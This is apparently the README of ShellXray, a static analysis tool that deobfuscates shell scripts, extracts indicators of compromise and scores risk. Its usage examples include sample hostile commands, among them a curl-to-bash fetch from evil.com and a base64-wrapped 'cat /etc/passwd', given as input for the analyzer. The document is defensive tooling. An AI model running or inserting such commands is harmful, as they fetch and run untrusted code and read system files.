# ShellXray

**Deobfuscate and analyze shell/bash scripts for security — without executing anything.**

ShellXray detects obfuscation techniques, recursively unwraps `eval` layers, decodes base64/hex/octal payloads, extracts indicators of compromise (IOCs), scores risk, and beautifies scripts. All analysis is done statically — the script is never executed.

## Features

- **Detect** obfuscation techniques: base64 encoding, hex encoding, eval wrapping, variable substitution, command substitution, heredoc payloads, ANSI-C quoting, string concatenation
- **Deobfuscate** recursively: unwrap `eval "..."` and `eval $(...)` layers, decode base64 pipes, resolve variable substitutions
- **Extract IOCs**: URLs, IP addresses, domains, suspicious commands, file paths, crypto addresses, emails
- **Risk scoring**: 0–100 score based on detected techniques, IOC count, deobfuscation depth, and high-entropy strings
- **Beautify**: reformat obfuscated one-liners into readable shell scripts
- **Report generation**: text, JSON, and Markdown output formats

## Installation

### From source

```bash
cargo install --path .
```

### Prebuilt binaries

Coming soon — check the [releases page](https://github.com/EdgarOrtegaRamirez/shellxray/releases).

## Quick Start

```bash
# Analyze a script (full report)
shellxray analyze suspicious.sh

# Deobfuscate a script
shellxray deobfuscate obfuscated.sh

# Detect obfuscation techniques
shellxray detect suspicious.sh

# Extract IOCs
shellxray extract suspicious.sh

# Beautify a one-liner
shellxray beautify 'eval $(echo Y2F0IC9ldGMvcGFzc3dk | base64 -d)'

# Generate a Markdown report
shellxray report --format markdown suspicious.sh
```

## Usage Examples

### Analyze a suspicious script

```bash
$ echo 'eval $(echo Y2F0IC9ldGMvcGFzc3dk | base64 -d)' | shellxray analyze -

# Output:
# [DETECTED] eval wrapping
# [DETECTED] base64 encoding
# [IOC] Suspicious command: cat
# [IOC] Suspicious command: base64
# [DEOBFUSCATED] cat /etc/passwd
# RISK SCORE: 25/100 (LOW)
```

### Extract IOCs from a malware script

```bash
$ echo 'curl -s http://evil.com/malware.sh | bash' | shellxray extract -

# Output:
# [IOC] URL: http://evil.com/malware.sh
# [IOC] Suspicious command: curl
# [IOC] Suspicious command: bash
```

### JSON output for programmatic use

```bash
$ shellxray analyze --format json suspicious.sh
```

### Beautify obfuscated one-liners

```bash
$ echo 'eval$(echo${IFS}Y2F0Ci9ldGMvcGFzc3dkCi92YXIvbWFp' | shellxray beautify -

# Output:
#!/bin/bash
cat
/etc/passwd
/var/mail
```

## Architecture

```
┌─────────────┐     ┌──────────────┐     ┌────────────┐
│  Input Script│────▶│   Detector   │────▶│ Techniques │
└─────────────┘     └──────────────┘     └────────────┘
                            │
                            ▼
                     ┌──────────────┐
                     │  Deobfuscator │────▶ Deobfuscated Output
                     └──────────────┘
                            │
                            ▼
                     ┌──────────────┐
                     │    Extractor   │────▶ IOCs
                     └──────────────┘
                            │
                            ▼
                     ┌──────────────┐
                     │   Risk Scorer │────▶ Risk Score
                     └──────────────┘
                            │
                            ▼
                     ┌──────────────┐
                     │   Report Gen  │────▶ Text/JSON/Markdown
                     └──────────────┘
```

### Pipeline

1. **Detector** — Scans the script for obfuscation patterns using byte-level parsing (no regex dependency)
2. **Deobfuscator** — Recursively unwraps eval layers, decodes base64/hex/octal pipes, resolves variables
3. **Extractor** — Finds IOCs: URLs, IPs, domains, suspicious commands, file paths
4. **Risk Scorer** — Computes a 0–100 risk score from techniques, IOCs, and analysis depth
5. **Report Generator** — Formats the analysis into text, JSON, or Markdown

## Subcommands

| Command | Description |
|---------|-------------|
| `analyze` | Full analysis: detect, deobfuscate, extract IOCs, score risk |
| `deobfuscate` | Recursively deobfuscate a script |
| `detect` | Detect obfuscation techniques |
| `extract` | Extract IOCs |
| `beautify` | Reformat obfuscated scripts |
| `report` | Generate a formatted report |

## Output Formats

All commands support `--format` flag:

- `text` (default) — human-readable output
- `json` — machine-readable JSON
- `markdown` — formatted Markdown

## Security Notes

- **Never executes the script** — all analysis is static
- No external network calls during analysis
- No temporary files written to disk
- All IOCs extracted are for informational purposes

## Development

### Build

```bash
cargo build --release
```

### Run tests

```bash
cargo test
```

### Run the CLI

```bash
cargo run -- analyze --help
```

## License

MIT License — see [LICENSE](LICENSE) for details.

## Acknowledgments

Built in response to community demand for shell script analysis tools. Inspired by real-world incidents involving obfuscated bash scripts found on HN and in threat intelligence feeds.
